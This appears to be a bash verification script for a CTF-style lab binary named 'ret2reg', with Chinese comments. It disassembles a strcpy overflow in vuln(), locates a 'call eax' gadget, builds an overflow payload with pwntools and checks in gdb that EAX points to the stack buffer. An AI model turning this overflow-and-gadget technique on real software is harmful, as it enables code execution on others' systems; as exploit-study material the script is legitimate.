#!/bin/bash
# ret2reg 关键机制证据：strcpy 返回后 eax = 栈上缓冲区起始地址；返回地址处为 call eax gadget
set -u
ROOT="$(cd "$(dirname "$0")/.." && pwd)"  # 仓库内相对定位
BIN="$ROOT/src/bin"
cd "$BIN" || exit 1

echo "===== ret2reg 的 CET 相关 note（checksec 显示 SHSTK/IBT Enabled 的来源） ====="
echo "\$ readelf -n ret2reg"
readelf -n ret2reg
echo
echo "===== vuln() 反汇编：strcpy 目标 [ebp-0x208]，保存的返回地址在 +0x20c ====="
echo "\$ objdump -d -M intel --disassemble=vuln ./ret2reg"
objdump -d -M intel --disassemble=vuln ./ret2reg
echo
echo "===== _init 中的 call eax gadget (0x804901d) ====="
echo "\$ objdump -d -M intel --start-address=0x08049000 --stop-address=0x08049030 ./ret2reg"
objdump -d -M intel --start-address=0x08049000 --stop-address=0x08049030 ./ret2reg
echo
echo "===== gdb 验证：leave 前 eax 指向 argv[1] 拷贝后的栈缓冲区起始处 ====="
python3 - <<'PY'
from pwn import *
context.log_level = 'error'
open('/tmp/reg_arg', 'wb').write(b'A'*0x20c + p32(0x0804901d))
print('argv[1] = 0x20c*"A" + p32(0x0804901d)，共 %d 字节' % (0x20c + 4))
PY
echo "\$ gdb -q -batch -ex 'b *0x80491c9' -ex 'run \"\$(cat /tmp/reg_arg)\"' ./ret2reg"
gdb -q -batch \
  -ex 'set pagination off' -ex 'set confirm off' \
  -ex 'b *0x80491c9' \
  -ex 'run "$(cat /tmp/reg_arg)"' \
  -ex 'printf "leave 前: EAX=%#x, &buf([ebp-0x208])=%#x, [ebp+4](返回地址)=%#x\n", $eax, $ebp-0x208, *(unsigned int*)($ebp+4)' \
  -ex 'x/2i 0x0804901d' \
  ./ret2reg 2>&1 | grep -E 'leave 前|call |0x804901|Breakpoint'
